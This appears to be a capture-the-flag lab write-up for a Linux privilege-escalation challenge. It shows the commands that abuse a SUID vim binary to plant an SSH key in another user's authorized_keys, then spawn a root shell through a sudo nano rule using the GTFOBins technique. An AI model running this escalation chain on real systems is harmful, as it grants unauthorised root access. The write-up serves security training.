* **Difficulty**: Medium
* **Categories**: SSH, Weak File Permissions
* **Description**: The user can create an SSH key to another user. The other used can execute a GTFOBIN as SUDO.
* **Author**: malwaredetective

After logging into host, you discover a text file and an SUID binary. 

```
hacker@root-crawler-level-9:~$ ls -l
total 4036
-rw-r--r-- 1 hacker   hacker       208 Jun 27 23:38 note.txt
-rwsr-xr-x 1 zerocool zerocool 4126400 Jun 27 23:38 vim
```

The note contains a message from a user named `zerocool`, challenging you to stop using `nano` and make the switch to `vim`. 

```
hacker@root-crawler-level-9:~$ cat note.txt
If you want to be a real linux guru, than you HAVE to use vim! Stop using nano like a script kiddie. I set you up some challenges on my home drive. Try working through them when you get a chance.

- Zerocool
```

The `vim` binary is owned by `zerocool` and has the SUID binary set. We should be able to use it to create files within zerocool's home directory. This means that we might be able to add an SSH key into `/home/zerocool/.ssh/authorized_keys`.

Our user already has an SSH key created, let's copy it to our clipboard before attempting to add our key to zerocool's home directory.

```
hacker@root-crawler-level-9:~$ ls -l .ssh/
total 8
-rw------- 1 hacker hacker 1831 Jun 17 17:14 id_rsa
-rw-r--r-- 1 hacker hacker  402 Jun 17 17:14 id_rsa.pub
```

```
hacker@root-crawler-level-9:~$ cat .ssh/id_rsa.pub
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC3jHwUJFM1G14hwWf0S7tlQxJ9elRBx3SmEF5ycW9pVAhocSvvW6ftMGItYM8WZ5xvT6TgpoPgnHkzX0OAnsJQ6sz7s21gIp5ysFS8VClTJiAgTMANwV53PaWDMKrGeFACQLNtMmWEryhE7h6C27P94OhM6FLhmmnwSKPmQvua2bDYFpvR6CI6DyWdrrzzkbB326vS66ngxAlDtg7K1uxQRlfP+qzdlI6beEgI14ADCzjYVb1tvzGGj5qU6cgGcbD3isrgS5br02MW6OyQlfJqZuYQ5Y6vk54FyNbeeo74zAWMFb7ocS8pbFKUrMJaYW3R/2ecAyFZdmLIr2m5eYFV root@buildkitsandbox
```

With the key copied to your clipboard, run `./vim /home/zerocool/.ssh/authorized_keys` and paste the contents of your public key. Then save your modifications and close vim with: `:wq!`.
 
We can now SSH into zerocool's account: `ssh zerocool@localhost`.

Checking zerocool's SUDO rights, we discover that he is a complete hypocrite! As his account has SUDO privileges to execute `nano`. 

```
zerocool@root-crawler-level-9:~$ sudo -l
Matching Defaults entries for zerocool on root-crawler-level-9:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin,
    use_pty

User zerocool may run the following commands on root-crawler-level-9:
    (ALL) NOPASSWD: /usr/bin/nano
```

`nano` is a known GTFOBin: https://gtfobins.github.io/gtfobins/nano/#sudo and we can escalate our privileges with the following series of commands:

```
sudo nano
^R^X
reset; sh 1>&0 2>&0
```

> The `^` stands for the `Ctrl` key.

```
# id
uid=0(root) gid=0(root) groups=0(root)
```


















